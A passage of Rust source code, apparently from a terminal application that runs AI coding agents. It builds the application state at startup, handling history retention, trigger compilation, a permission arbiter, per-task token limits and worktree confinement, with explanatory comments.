            false => tervin_work::Store::open_current(&board)?,
        });
        if opens {
            // Before anything below can record a folder, which would then count as used (#1070).
            crate::project_extras::read_used_projects(&store, &work);
            crate::connect::install(Arc::clone(&store), Arc::clone(&work));
        }
        let mut notices = Vec::new();
        let rules = Arc::new(RulesEngine::new());
        for rule in stored_rules(&store, &mut notices) {
            rules.add_rule(rule);
        }
        // A project's allow decides only while its file on disk is the set the decision read
        // and the person's approval is of those bytes, asked at the moment it would decide (#101).
        let vouch_store = store.clone();
        rules.vouch_with(Arc::new(move |rule, read, ctx| {
            crate::project_rules::vouches(&vouch_store, rule, read, ctx)
        }));

        // Retention, applied at startup.
        //
        // Agent transcripts are the part of history people lose: a session ends and the
        // conversation goes with it. Tervin keeps them so "what did I ask about this
        // last week" is answerable — but keeping them forever would grow the database
        // without bound, so old ones are pruned and the window is the user's to set.
        //
        // Blocks are deliberately exempt: a command and its output are small and stay
        // useful for years, while a transcript is large and stops being useful quickly.
        // A window that cannot be read may be "for ever", so nothing is deleted on a guess (#482).
        let retention = store
            .kv_get(RETENTION_KEY)
            .and_then(stored_retention)
            .unwrap_or_else(|e| {
                notices.push(format!(
                    "Could not read how long to keep history: {e}. Nothing was deleted."
                ));
                0
            });
        // The registry exists before the state that owns it, because the first task
        // Tervin performs is the prune immediately below.
        let tasks = crate::tasks::Tasks::new();
        let handoff_snapshots = crate::handoff_snapshots::HandoffSnapshots::default();
        // An agent another Tervin left running comes back to its record, however old that is (#911).
        let held = crate::holds::threads();
        if let Err(e) = &held {
            notices.push(format!("No old agent history was deleted: {e}"));
        }
        if let (true, Ok(held)) = (opens && retention > 0, held) {
            match crate::tasks::prune_history(&tasks, &store, &handoff_snapshots, retention, &held)
            {
                Ok(0) => {}
                Ok(removed) => {
                    tracing::info!("pruned {removed} agent events older than {retention} days")
                }
                Err(e) => notices.push(format!(
                    "Could not prune old agent history: {e}. Nothing was lost."
                )),
            }
            // Saved terminal output ages out on the same window. It is bulkier than an
            // event and is raw output, so keeping it longer than the transcripts it sits
            // beside would be the wrong way round.
            if let Err(e) = store.prune_scrollback(retention) {
                tracing::warn!("could not prune saved scrollback: {e}");
            }
        }

        // After retention, so it never writes back what that removed.
        if opens {
            match crate::commands::restore_handoff_receipts(&store) {
                Ok(0) => {}
                Ok(n) => tracing::info!("wrote {n} handoff receipts again from the ledger"),
                Err(e) => tracing::warn!(
                    "handoff receipts could not be checked against the ledger: {}",
                    e.message
                ),
            }
        }

        let (mut profiles, profile_error) = ProfileConfig::load();
        if let Some(err) = profile_error {
            // The window says it and shows what could be read. A launch may rest on the rest.
            anyhow::ensure!(opens, "{err}");
            notices.push(err);
        }
        // Write the file on first run so there is something to edit. Only where nothing is
        // there, not even a link whose target is missing: that is the person's file on a
        // disk that is not mounted, and `load` has said it cannot be read (#532).
        if opens && ProfileConfig::path().symlink_metadata().is_err() {
            match profiles.save() {
                Ok(_) => profiles = profiles.as_written(),
                Err(e) => notices.push(format!("Could not write the agent profile file: {e}")),
            }
        }

        // Terminal profiles, the same way: read at startup, written on first run so the
        // file exists to be edited, and a parse failure reported rather than swallowed.
        let (terminal_profiles, terminal_error) = TerminalProfileConfig::load();
        if let Some(err) = terminal_error {
            notices.push(err);
        }
        if opens && TerminalProfileConfig::path().symlink_metadata().is_err() {
            if let Err(e) = terminal_profiles.save() {
                notices.push(format!("Could not write the terminal profile file: {e}"));
            }
        }

        // Same for MCP: an empty file that explains itself beats a feature nobody
        // discovers because it has no visible surface.
        let mcp_path = agent_runtime::McpConfig::path();
        if opens && mcp_path.symlink_metadata().is_err() {
            let _ = agent_runtime::McpConfig::write_example(&mcp_path);
        }
        if let (_, Some(error)) = agent_runtime::McpConfig::load() {
            notices.push(error);
        }

        // `settings.toml` over the rows the window reads, before the window reads them, so a
        // file copied onto a fresh profile is what the first paint shows (#333).
        if opens {
            let settings = crate::settings_file::path();
            notices.extend(crate::settings_file::load(&store, &settings));
        }

        // Triggers, compiled once here rather than per pane or per read.
        //
        // Every trigger that did not compile becomes a notice, for the reason a profile
        // file that stops parsing does: a regular expression that was valid under the
        // `regex` version Tervin shipped last and is not under this one would otherwise
        // become a trigger that silently stopped firing, which is indistinguishable from
        // a trigger whose output never arrived. Settings reports the same list when the
        // set is saved; this is for the run where nobody opens Settings.
        // A revision no stored value has, so a set that could not be read is read again.
        let (stored_triggers, unreadable, revision) =
            read_triggers_at(&store).unwrap_or_else(|e| {
                let sentence =
                    format!("Your saved triggers could not be read, so none are running: {e}.");
                (Vec::new(), Some(sentence), String::new())
            });
        let revision = if unreadable.is_some() {
            String::new()
        } else {
            revision
        };
        if let Some(sentence) = unreadable {
            notices.push(sentence);
        }

        let spill_dir = store.spill_dir(&tervin_core::paths::data_dir().join("blocks"))?;
        std::fs::create_dir_all(&spill_dir)?;
        // The files of commands a crash or a restart cut short, which nothing else removes
        // (#312). Off the start, and not at all when the names that keep a file are unknown.
        if let (true, Ok(named)) = (opens, store.spill_paths()) {
            let dir = spill_dir.clone();
            std::thread::spawn(move || block_engine::sweep_spills(&dir, &named, SPILL_SWEEP_AGE));
        }

        // A previously chosen project wins over any inferred default: reopening
        // Tervin should land where the user left off.
        let project_root = one_launch.unwrap_or_else(|| {
            (store.kv_get(LAST_PROJECT_KEY).ok().flatten())
                .map(PathBuf::from)
                .filter(|p| p.is_dir())
                .unwrap_or_else(default_project_root)
        });

        // The project's own triggers are compiled alongside the user's, after them, so
        // one `RegexSet` answers "which of these matched" for both kinds in one pass and
        // the user's own are the ones that fit when the compiled cap is reached.
        //
        // Only the problems from the user's own set become notices. A project trigger
        // that does not compile is the mistake of whoever committed it, and the person
        // reading the rail has just cloned their repository — the argument
        // `WorkspaceDirectory.tsx` makes for being a panel rather than a dialog. Those
        // are reported there, by `workspace_dir`.
        // Resolved once, before it is read, so the files and the key are one directory's.
        let read_root =
            std::fs::canonicalize(&project_root).unwrap_or_else(|_| project_root.clone());
        let found = block_engine::workspace_dir::discover(&read_root);
        let project_triggers = found.triggers();
        let (compiled, problems) = compile_composed(
            &stored_triggers,
            &project_triggers,
            Some(project_read(&read_root, found.digest)),
        );
        for problem in problems
            .iter()
            .filter(|p| p.source == block_engine::TriggerSource::Global)
        {
            notices.push(problem.sentence());
        }
        let triggers = ActiveTriggers {
            compiled: Arc::new(compiled),
            problems,
        };

        let containers = Arc::new(crate::containers::Reaper::new(
            agent_runtime::isolation::records_dir(),
            work.clone(),
            GitService::new(),
        ));
        if opens {
            crate::containers::start(containers.clone());
            crate::work::arena::settle_abandoned(&work);
            crate::remote::settle_cut_short(&work, &store);
            crate::remote::moving::settle_left(&work, &store);
        }
        let state = Arc::new(Self {
            held: crate::holds::Held::default(),
            holds: Arc::default(),
            agent_answers: Default::default(),
            thread_forms: Arc::default(),
            launch_terms: Arc::default(),
            token_limits: Mutex::default(),
            recorder: Arc::new(Recorder::new(Arc::clone(&store))?),
            terminals: terminals(&store),
            panes: RwLock::new(HashMap::new()),
            tmux_panes: RwLock::new(HashMap::new()),
            secure_input: RwLock::new(HashMap::new()),
            pane_order: Mutex::new(()),
            program_banners: Mutex::new(HashMap::new()),
            pane_places: Mutex::new(HashMap::new()),
            closed_windows: Mutex::new(HashSet::new()),
            window_openings: Mutex::new(HashMap::new()),
            retained_scrollback: Mutex::new(HashMap::new()),
            program_notices: Mutex::new(HashMap::new()),
            keep_awake: Mutex::new(None),
            fetched_extensions: Default::default(),
            looked_catalogues: Default::default(),
            proofmesh: crate::proofmesh::Proofmesh::default(),
            proofmesh_watch: crate::proofmesh_watch::Watch::default(),
            sidecars: crate::sidecar::Sidecars::default(),
            language_servers: crate::language_server::Servers::default(),
            programs: crate::sidecar::Sidecars::of_extensions(),
            // This binary, which answers `tervin preview` before it starts the app.
            previews: Arc::new(crate::drive::Previews::new(
                std::env::current_exe().unwrap_or_else(|_| PathBuf::from("tervin")),
                {
                    let store = Arc::clone(&store);
                    Arc::new(move |record: &crate::drive::Record| {
                        crate::drive::audit(&store, record)
                    })
                },
            )),
            secret_address: Arc::new(crate::secret_address::Desk::new(Arc::clone(&store))),
            phone: Arc::new(crate::phone::Phone::new(Arc::clone(&store))),
            mcp_sign_ins: Arc::new(crate::mcp_sign_in::SignIns::new(
                tervin_core::paths::config_dir().join("mcp-sign-ins.json"),
                Arc::new(crate::variable_sets::Login("Tervin MCP sign-in")),
                Arc::clone(&store),
            )),
            store,
            work,
            launches: crate::work::Launches::default(),
            arenas: Default::default(),
            verdicts: tokio::sync::Mutex::new(()),
            containers: containers.clone(),
            isolation: RwLock::default(),
            git: GitService::new(),
            files: FileIndex::new(),
            index_pending: Mutex::new(None),
            indexing_text: Default::default(),
            rules: rules.clone(),
            // Populated below, once the arbiter can reference the finished state.
            agents: RwLock::new(RuntimeRegistry::new(None)),
            discovery: crate::providers::DiscoveryCache::default(),
            arbiter: RwLock::new(None),
            profiles: RwLock::new(profiles),
            profiles_again: std::sync::atomic::AtomicBool::new(false),
            terminal_profiles: RwLock::new(terminal_profiles),
            threads: RwLock::new(HashMap::new()),
            handoff_snapshots,
            worktrees: RwLock::new(HashMap::new()),
            placing: RwLock::new(HashMap::new()),
            starting: RwLock::default(),
            unseen: Mutex::default(),
            open_files: Mutex::new(HashMap::new()),
            window_files: crate::window_files::AllFiles::default(),
            pages: Arc::default(),
            spill_dir,
            project_root: Mutex::new(project_root),
            startup_notices: RwLock::new(notices),
            pane_agents: crate::pane_agents::PaneAgents::new(),
            agent_pause: Default::default(),
            color_scheme: Mutex::new(ColorSchemeState::default()),
            clipboard_reads: Default::default(),
            agent_blocks: crate::agent_blocks::AgentBlocks::new(),
            tasks,
            completions: Arc::new(CompletionCache::new()),
            // Nothing registered until `hotkey::restore` has asked the OS and been
            // answered, which happens in `run`'s setup rather than here: this type is
            // built before there is an app handle to register through.
            hotkey: crate::hotkey::Hotkey::default(),
            quick_hotkey: crate::hotkey::Hotkey::default(),
            triggers: RwLock::new(Arc::new(triggers)),
            project_triggers: RwLock::new(Arc::new(project_triggers)),
            trigger_change: Mutex::new(()),
            global_triggers: Mutex::new((revision, Arc::new(stored_triggers.clone()))),
            project_consent: Mutex::new(None),
            matches: RwLock::new(Vec::new()),
            loop_guard: Mutex::new(HashMap::new()),
            consent_answers: Mutex::new(HashMap::new()),
            captures: crate::trigger_capture::PendingCaptures::default(),
            origins: Arc::new(crate::origin::PendingOrigins::default()),
            blocks: Arc::new(crate::block_watch::BlockWatch::default()),
            thread_watch: Arc::default(),
            screens: Arc::default(),
            ctl_splits: Arc::default(),
            letters: Arc::default(),
            assistant: Arc::default(),
            tmux_cc: crate::tmux_cc::TmuxCc::new(),
            moves: crate::pane_move::Moves::default(),
            giving: Default::default(),
            // Off until something reads the stored setting and starts one — which is
            // `crate::run` and the Settings toggle, never this constructor. A test
            // building state must not open a socket another process could write to.
            ctl: Mutex::new(None),
        });

        // Build the file index off the startup path: walking a large project takes
        // long enough to delay the first window paint.
        //
        // As a task rather than only a log line, because this is the one piece of
        // startup work a user can notice — completion is empty until it finishes, and
        // on a large tree that is long enough to look broken.
        if opens {
            let files = state.files.clone();
            let root = state.project_root();
            // Taken here, not on the thread: a project change asked for while the thread
            // waits to run must replace this walk, not be replaced by it.
            let ticket = files.ticket();
            let indexing = Arc::clone(&state);
            std::thread::spawn(move || {
                let snapshot =
                    crate::tasks::index_project_with(&indexing.tasks, &files, &root, ticket);
                crate::knowledge::spawn_index(&indexing);
                tracing::info!(
                    "indexed {} files and {} directories in {}ms{}",
                    snapshot.file_count(),
                    snapshot.dir_count(),
                    snapshot.duration_ms,
                    if snapshot.truncated {
                        " (truncated)"
                    } else {
                        ""
                    }
                );
            });
        }

        if opens {
            crate::tasks::prune_audit_in_background(&state);
        }

        // Wire Tervin Rules in as the permission arbiter. This only takes effect
        // for runtimes that actually ask; for the rest the UI reports approvals
        // as provider-native.
        // Weak, because `AppState` is about to hold the arbiter this closure is going
        // into. A strong reference here would be a cycle that keeps the whole
        // application state alive for the life of the process — including the database
        // handle and every open pane — and nothing would ever say so.
        let for_ground = Arc::downgrade(&state);
        let (for_limit, for_pause) = (for_ground.clone(), for_ground.clone());
        let for_start = for_ground.clone();
        let arbiter: Arc<dyn PermissionArbiter> = Arc::new(TervinArbiter {
            rules,
            recorder: Arc::clone(&state.recorder),
            holds: Arc::clone(&state.holds),
            terms: Arc::clone(&state.launch_terms),
            limit: Arc::new(move |thread_id| for_limit.upgrade()?.at_token_limit(thread_id)),
            pause: Arc::new(move |thread_id| {
                if let Some(state) = for_pause.upgrade() {
                    state.pause(thread_id);
                }
            }),
            ground: Arc::new(move |thread_id, cwd| match for_ground.upgrade() {
                Some(state) => state.ground_for(thread_id, cwd),
                // The application is going away. Nothing is known about the ground, and
                // `Ground::default()` is exactly that: every path places as elsewhere and
                // nothing claims to be inside a worktree that can no longer be asked
                // about.
                None => rules_engine::Ground {
                    cwd: cwd.to_string(),
                    ..Default::default()
                },
            }),
            publish_guard: Arc::new(crate::publish_guard::Guard::locate),
            breaker: Arc::new(crate::circuit_breaker::Breaker::find),
            started_in: Arc::new(move |thread_id| for_start.upgrade()?.started_in(thread_id)),
            notes: RwLock::default(),
        });
        let tasks = Arc::new(crate::gates::Completion {
            board: Arc::clone(&state.work),
            recorder: Arc::clone(&state.recorder),
        });
        let for_trust = Arc::downgrade(&state);
        *state.agents.write() = RuntimeRegistry::with_forms(
            Some(arbiter.clone()),
            Some(tasks),
            Some(state.thread_forms.clone()),
            Some(Arc::new(crate::mcp_door::Doors(Arc::clone(
                &state.mcp_sign_ins,
            )))),
            Some(Arc::new(move |folder, resume| match for_trust.upgrade() {
                Some(state) => crate::muse_trust::agreed(&state, folder, resume),
                None => Err("Tervin is closing.".into()),
            })),
        );
        // ACP agents added in Settings, rebuilt from their saved profiles by Add's own
        // construction, so their arguments mean after a restart what they meant before it.
        // One whose id is a built-in's keeps the built-in, and `resolve_launch` refuses its
        // profile if it runs another program. `tests/added_acp_agents.rs` builds state over
        // a saved file to hold this.
        let saved_profiles = state.profiles.read().profiles.clone();
        {
            let mut agents = state.agents.write();
            for spec in saved_profiles
                .iter()
                .filter_map(crate::commands::added_acp_spec)
            {
                if agents.get(&spec.runtime_id).is_none() {
                    agents.add_acp_agent(spec, Some(arbiter.clone()));
                }
            }
        }
        // Endpoints the user added by hand, which `agents.toml` holds the address of.
        // Reading them back here is the half that makes them survive a restart: a
        // registry built without them has never heard of an endpoint the user added.
        // Cloned rather than read in place, so the two locks are never held at once.
        //
        // `tests/config_reload.rs`'s `an_endpoint_already_in_agents_toml_is_registered_at_startup`
        // is what holds this line. The tests in `agent-runtime` that prove the file
        // round-trips build their own registry and call this themselves, so they mirror
        // these two lines rather than run them, and deleting the pair left every one of
        // them green while the endpoint was once again gone on the next launch.
        let saved_endpoints = state.profiles.read().endpoints.clone();
        state.agents.write().apply_saved_endpoints(&saved_endpoints);
        *state.arbiter.write() = Some(arbiter);
        if !opens {
            state.held.only_kept(read_root.clone());
            // A question nobody can be shown stays open, which ends the launch, because the answer
            // given without a window would be a no the person did not give.
            state
                .thread_forms
                .show_with(Box::new(|_| Some(Box::new(|| {}))));
        }
        // The project open at launch meets its own rules before anything runs in it (#101).
        crate::project_rules::reload(&state, &read_root);

        if opens {
            follow_stored_triggers(Arc::downgrade(&state))?;
        }
        Ok(state)
    }

    /// How long agent history is kept, in days. Zero disables pruning. An error where the
    /// setting could not be read, because the default is not what it says.
    pub fn read_retention_days(&self) -> Result<u32, StoreError> {
        stored_retention(self.store.kv_get(RETENTION_KEY)?)
    }

    /// Record that a pane started, or stopped, reading input it does not echo.
    ///
    /// Returns whether this changed the answer, so a caller can announce a transition
    /// without keeping a second copy of the state to compare against. The pty already
    /// reports edges only; this makes the host's own record idempotent as well, which
    /// matters on the daemon path — an attach is told the state of a pane already
    /// holding one, and that arrival is not a new edge.
    pub fn set_secure_input(&self, pane_id: &PaneId, active: bool) -> bool {
        if active {
            let mut held = self.secure_input.write();
            let began = !held.contains_key(pane_id);
            held.entry(pane_id.clone()).or_insert_with(Instant::now);
            drop(held);
            // Here and not at the wait's next look, which a short prompt could begin and end
            // between. Whatever it was asking about, the pane has read a password since.
            self.screens
                .watches
                .end(pane_id.as_str(), crate::ctl::screen_wait::End::SecureInput);
            crate::dictation::reads_password(pane_id);
            return began;
        }
        let ended = self.secure_input.write().remove(pane_id).is_some();
        if ended {
            // Here, where every way of ending comes through: a banner about a question that
            // was answered would send the person to a pane that asks nothing (#976).
            crate::macos::notify::withdraw(&crate::notices::password_id(pane_id));
        }
        ended
    }

    /// When the question this pane asks now began.
    pub fn secure_input_since(&self, pane_id: &PaneId) -> Option<Instant> {
        self.secure_input.read().get(pane_id).copied()
    }

    /// The command running in a pane, as its shell reported it.
    pub fn running_command(&self, pane_id: &PaneId) -> Option<String> {
        let block = self.panes.read().get(pane_id)?.builder.open_block_id()?;
        Some(self.blocks.get(&block)?.command)
    }

    /// Where the window last said a pane sits.
    pub fn pane_place(&self, pane_id: &PaneId) -> Option<crate::macos::notify::program::Place> {
        let places = self.pane_places.lock();
        let mut all = places.values().flatten();
        all.find(|p| p.pane_id == pane_id.as_str()).cloned()
    }

    /// The terminals that go on without this process, with the tab each is shown in.
    pub fn kept_terminals(&self) -> Result<Vec<crate::kept::Kept>, String> {
        let Some(socket) = self.terminals.kept_socket() else {
            return Ok(Vec::new());
        };
        let mut kept = crate::kept::list(&socket)?;
        for terminal in &mut kept {
            let id = PaneId::from_external(terminal.pane_id.clone());
            if let Some(place) = self.pane_place(&id) {
                terminal.tab = Some(place.tab);
                terminal.at = place.at.is_some().then(|| place.words());
            }
        }
        kept.sort_by_key(|terminal| terminal.tab.unwrap_or(u32::MAX));
        Ok(kept)
    }

    /// Whether this pane is reading input it does not echo.
    ///
    /// The question every gate in this crate asks before it persists a pane's screen or
    /// hands its keystrokes to anything else.
    pub fn is_secure_input(&self, pane_id: &PaneId) -> bool {
        self.secure_input.read().contains_key(pane_id)
    }

    /// Close the recorder at quit, writing first what each approval still owes: nothing said its
    /// agent heard it before Tervin went (#688).
    pub fn close_recorder(&self, within: Duration) -> bool {
        self.holds.close(&self.recorder);
        self.recorder.close(within)
    }

    /// The permission arbiter, for adapters registered after startup.
    pub fn arbiter(&self) -> Option<Arc<dyn PermissionArbiter>> {
        self.arbiter.read().clone()
    }

    /// Resolve the agent profile to launch with.
    pub fn profile(&self, id: Option<&str>) -> Option<AgentProfile> {
        let profiles = self.profiles.read();
        match id {
            Some(id) => profiles.get(id).cloned(),
            None => profiles.default_or_first().cloned(),
        }
    }

    pub fn project_root(&self) -> PathBuf {
        self.project_root.lock().clone()
    }

    /// Hold every action of this Thread to its Role's level, and to its Task's token limit where
    /// it has a Task, from now on.
    pub fn hold_to(
        &self,
        thread_id: &ThreadId,
        level: tervin_core::PermissionLevel,
        task: impl Into<Option<tervin_core::TaskId>>,
        role: Option<RoleHold>,
    ) -> Result<(), tervin_work::WorkError> {
        let task = task.into();
        let _moving = self.token_limits.lock();
        let tokens = match &task {
            Some(task) => self.work.token_use(task)?.unwrap_or_default(),
            None => Default::default(),
        };
        let mut terms = self.launch_terms.write();
        if let Some(task) = &task {
            terms.tasks.entry(task.clone()).or_insert(tokens);
        }
        let launched = Launched {
            level,
            task,
            counted: 0,
            role,
        };
        terms.threads.insert(thread_id.clone(), launched);
        Ok(())
    }

    /// Stop holding a Thread whose agent did not start, as [`Self::hold_to`] held it.
    pub fn release_hold(&self, thread_id: &ThreadId) {
        self.launch_terms.write().threads.remove(thread_id);
    }

    /// How an action of a Thread driving a preview is judged (spec 044), while the Thread runs:
    /// as its other actions are, with its permission level and its Task's token limit, here
    /// where every agent's context is made. `actor` says who held its token.
    pub fn drive_context(&self, thread_id: &str, actor: String) -> Option<ActionContext> {
        let id = ThreadId::from_external(thread_id.to_string());
        let running = self
            .threads
            .read()
            .get(&id)
            .is_some_and(|thread| thread.session.is_running());
        if !running {
            return None;
        }
        // A statement of its own, so its guard is gone before `at_token_limit` takes the same
        // lock to write: inside the literal below it would live on, and wait on itself (#823).
        let level = self
            .launch_terms
            .read()
            .threads
            .get(&id)
            .map(|launched| launched.level)
            .unwrap_or_default();
        let terms = rules_engine::Terms {
            level,
            limit: self.at_token_limit(&id),
            ..Default::default()
        };
        let cwd = self.project_root().display().to_string();
        let mut ctx = ActionContext::agent(actor, cwd.clone(), id, true, terms);
        ctx.ground = self.ground_at(&cwd);
        Some(ctx)
    }

    /// The token limit this Thread's Task has reached, counting first what its runtime has
    /// reported since the last look.
    ///
    /// From memory, and the board is written to elsewhere: this is asked on the way to every
    /// answer an agent is given, and a refusal must not wait on a database (#442).
    pub fn at_token_limit(&self, thread_id: &ThreadId) -> Option<rules_engine::LimitReached> {
        let reported = self
            .threads
            .read()
            .get(thread_id)
            .and_then(|thread| thread.session.tokens_used());
        let mut terms = self.launch_terms.write();
        let LaunchTerms {
            threads,
            tasks,
            unkept,
        } = &mut *terms;
        let launched = threads.get_mut(thread_id)?;
        let task = launched.task.as_ref()?;
        let tokens = tasks.get_mut(task)?;
        // A total that went down is a runtime recounting, not tokens given back.
        let new = reported.unwrap_or(0).saturating_sub(launched.counted);
        if new > 0 {
            launched.counted += new;
            tokens.used = Some(tokens.used.unwrap_or(0) + new);
        }
        let owed = new + unkept.remove(task).unwrap_or(0);
        if owed > 0 {
            let (work, task) = (Arc::clone(&self.work), task.clone());
            let terms = Arc::clone(&self.launch_terms);
            tokio::task::spawn_blocking(move || {
                if let Err(e) = work.add_tokens(&task, owed) {
                    tracing::warn!("a Task's tokens could not be kept yet: {e}");
                    *terms.write().unkept.entry(task).or_default() += owed;
                }
            });
        }
        match *tokens {
            tervin_work::TokenUse {
                limit: Some(limit),
                used: Some(used),
            } if used >= limit => Some(rules_engine::LimitReached {
                task_id: task.to_string(),
                used,
                limit,
            }),
            _ => None,
        }
    }

    /// End this Thread's turn, so an agent nobody answered stops rather than trying the next
    /// thing.
    pub fn pause(&self, thread_id: &ThreadId) {
        let session = self
            .threads
            .read()
            .get(thread_id)
            .map(|thread| thread.session.clone());
        if let Some(session) = session {
            tokio::spawn(async move {
                if let Err(e) = session.interrupt().await {
                    tracing::warn!("an agent at its token limit could not be paused: {e}");
                }
            });
        }
    }

    /// End the turn of an agent past its Task's token limit, and say why.
    ///
    /// For a runtime that does most of its work without asking: holding what it asks about
    /// would let it run on. One with no turn to report asks about everything instead.
    pub fn stop_past_limit(&self, thread_id: &ThreadId) -> Option<String> {
        let reached = self.at_token_limit(thread_id)?;
        let running = self
            .threads
            .read()
            .get(thread_id)
            .is_some_and(|thread| thread.session.turn_active());
        // One already waiting on a person is stopped.
        let asked = self.rules.pending_requests().iter().any(|request| {
            request.thread_id.as_ref() == Some(thread_id)
                && request.limit.is_some()
                && self.holds.is_waiting(&request.id)
        });
        if !running || asked {
            return None;
        }
        self.pause(thread_id);
        Some(reached.to_string())
    }

    /// Set a Task's limit, hold its agents to it from now on, and put every request the old
    /// one held to the rules again.
    pub fn set_token_limit(
        &self,
        task: &tervin_core::TaskId,
        limit: Option<u64>,
    ) -> Result<(), tervin_work::WorkError> {
        let moving = self.token_limits.lock();
        self.work.set_token_limit(task, limit)?;
        if let Some(tokens) = self.launch_terms.write().tasks.get_mut(task) {
            tokens.limit = limit;
        }
        drop(moving);
        for request in self.rules.pending_requests() {
            let held = request
                .limit
                .as_ref()
                .is_some_and(|l| l.task_id == task.as_str());
            if held && self.rules.withdraw(&request.id) {
                withdraw_banner(&self.recorder, &request.id, crate::macos::notify::withdraw);
                self.holds.release(&request.id, HeldAnswer::AskAgain);
            }
        }
        Ok(())
    }

    /// Where an action is standing, so the paths it names can be placed.
    ///
    /// The one place the three roots are gathered, because the alternative is each
    /// caller deciding for itself what counts as "the project" — and a blast radius that
    /// measured against a different root than the confinement checks do would draw a
    /// boundary the product does not actually enforce.
    ///
    /// `thread_id` picks the worktree: a Thread given one of its own is confined to it,
    /// and a Thread without one is not confined at all, so `worktree_root` is `None`
    /// rather than the project root. That distinction is the whole of what the
    /// `InsideProject` reach reports.
    pub fn ground_for(&self, thread_id: Option<&ThreadId>, cwd: &str) -> rules_engine::Ground {
        self.ground_in(thread_id.and_then(|id| self.place_of(id)), None, cwd)
    }

    /// The worktree Thread `id` works in, with the repository it was cut from.
    fn place_of(&self, id: &ThreadId) -> Option<(PathBuf, PathBuf)> {
        let worktree = {
            // Both read under the one guard: registration moves an entry from `placing` to
            // `worktrees`, and two separate reads could miss it in both (#625 review).
            let registered = self.worktrees.read();
            let found = registered.get(id).cloned();
            found.or_else(|| self.placing.read().get(id).cloned())
        }?;
        Some((worktree.path, worktree.repo))
    }

    /// Where an action at `cwd` stands, in `worktree` and the repository it was cut from where it
    /// stands in one, and `held_to` the denies and asks of another place as well.
    pub fn ground_in(
        &self,
        worktree: Option<(PathBuf, PathBuf)>,
        held_to: Option<PathBuf>,
        cwd: &str,
    ) -> rules_engine::Ground {
        let (worktree, repository) = worktree.unzip();
        let ground = rules_engine::Ground {
            cwd: cwd.to_string(),
            repository: repository.map(|repo| repo.display().to_string()),
            worktree_root: worktree.map(|path| path.display().to_string()),
            held_to,
            project_root: Some(self.project_root().display().to_string()),
            // Read per call rather than cached at startup. It is one `getenv`, and a
            // cached value would be wrong in the one case it matters: a process whose
            // environment was replaced after launch.
            home: std::env::var("HOME").ok().filter(|h| !h.is_empty()),
            ..Default::default()
        };
        // Whoever stands here meets the project's own rules, opened in the window or not (#620).
        crate::project_rules::meet(&self.rules, &self.recorder, &ground);
        ground
    }

    /// The directory a Thread was started in, from before its agent can ask anything.
    ///
    /// In this order, and each lock let go before the next: a launch leaves `starting` and
    /// `placing` only once a later one here holds the Thread.
    pub fn started_in(&self, thread_id: &ThreadId) -> Option<PathBuf> {
        if let Some(dir) = self.starting.read().get(thread_id) {
            return Some(dir.clone());
        }
        if let Some(worktree) = self.placing.read().get(thread_id) {
            return Some(worktree.cwd.clone());
        }
        if let Some(worktree) = self.worktrees.read().get(thread_id) {
            return Some(worktree.cwd.clone());
        }
        let threads = self.threads.read();
        Some(threads.get(thread_id)?.placement.cwd().to_path_buf())
    }

    /// [`Self::ground_for`] for a line with no Thread named, such as one `tervin ctl` submits:
    /// a `cwd` inside a Thread's worktree stands where that Thread does (#620).
    ///
    /// After a restart Review is what fills that registry. Until it has, a line in a checkout
    /// Tervin recorded cutting is held to the denies and asks of the project it was cut from
    /// (#922), and gains nothing by it: only Review proves the directory is still that checkout.
    pub fn ground_at(&self, cwd: &str) -> rules_engine::Ground {
        let Ok(here) = std::fs::canonicalize(cwd) else {
            return self.ground_in(None, None, cwd);
        };
        let registered = self
            .worktrees
            .read()
            .values()
            .find(|w| here.starts_with(&w.path))
            .map(|w| (w.path.clone(), w.repo.clone()));
        let held_to = match registered {
            Some(_) => None,
            None => self.cut_from(&here),
        };
        self.ground_in(registered, held_to, cwd)
    }

    /// The place `here`, canonical, is in the project whose checkout it stands in, for a checkout
    /// Tervin cut: a Thread's that is running or being placed, else one it recorded cutting.
    pub(crate) fn project_place(&self, here: &Path) -> Option<PathBuf> {
        let of = |held: &HashMap<ThreadId, ThreadWorktree>| {
            let worktree = held.values().find(|w| here.starts_with(&w.path))?;
            Some(worktree.repo.join(here.strip_prefix(&worktree.path).ok()?))
        };
        let registered = {
            // One guard over both, as `place_of` reads them.
            let registered = self.worktrees.read();
            of(&registered).or_else(|| of(&self.placing.read()))
        };
        registered.or_else(|| self.cut_from(here))
    }

    /// The place `here`, canonical, was in the project whose checkout it is in, by the row Tervin
    /// recorded for that checkout: the Thread's, or the Task's once agent history is deleted.
    fn cut_from(&self, here: &Path) -> Option<PathBuf> {
        let cut_into = tervin_core::paths::worktrees_dir().canonicalize().ok()?;
        let name = here.strip_prefix(&cut_into).ok()?.components().next()?;
        let path = cut_into.join(name);
        let id = ThreadId::from_external(name.as_os_str().to_str()?);
        let recorded = |at: Option<&str>| at.is_some_and(|at| Path::new(at) == path);
        let thread = self.store.get_thread(&id).unwrap_or_else(|e| {
            tracing::warn!("the record of {id} could not be read: {e}");
            None
        });
        let repo = thread
            .filter(|thread| recorded(thread.worktree.as_deref()))
            .and_then(|thread| PathBuf::from(thread.launch?.repo?).canonicalize().ok());
        let repo = repo.or_else(|| {
            let every = tervin_work::TaskFilter {
                include_archived: true,
                ..Default::default()
            };
            // Another Task this build cannot read says nothing of this one.
            let (tasks, _) = self
                .work
                .tasks_naming_unreadable(&every)
                .inspect_err(|e| tracing::warn!("the board could not be read for {id}: {e}"))
                .ok()?;
            let task = tasks.into_iter().find(|task| {
                task.thread_id.as_ref() == Some(&id) && recorded(task.worktree.as_deref())
            })?;
            Path::new(&task.project_root)
                .ancestors()
                .find(|dir| dir.join(".git").exists())
                .map(Path::to_path_buf)
        })?;
        Some(repo.join(here.strip_prefix(&path).ok()?))
    }

    /// Whether a project index walk has been asked for and not yet finished.
    ///
    /// Nothing in the application reads this. It exists because the walker queue is
    /// otherwise unobservable from outside the crate, and the claim worth making about
    /// it — two project changes in a row leave the index describing the second — cannot
    /// be made without knowing when the walker has retired. `tests/project_root_follows.rs`
    /// is the caller. A test that instead slept and hoped would be asserting the
    /// machine's speed.
    pub fn index_is_walking(&self) -> bool {
        self.index_pending.lock().is_some()
    }

    /// The single door for pane input: tmux control-mode panes first, then whoever
    /// owns the PTYs.
    ///
    /// The order matters and the router lives here rather than in either registry,
    /// because neither may know the other exists: the PTY registry holds concrete
    /// sessions this process (or the daemon) spawned, and a control-mode pane has no
    /// PTY on this machine at all — its id resolves only in [`crate::tmux_cc`]. One
    /// method means one place the precedence is decided, instead of three commands
    /// each deciding it again.
    pub fn pane_write(&self, pane_id: &PaneId, data: &[u8]) -> anyhow::Result<()> {
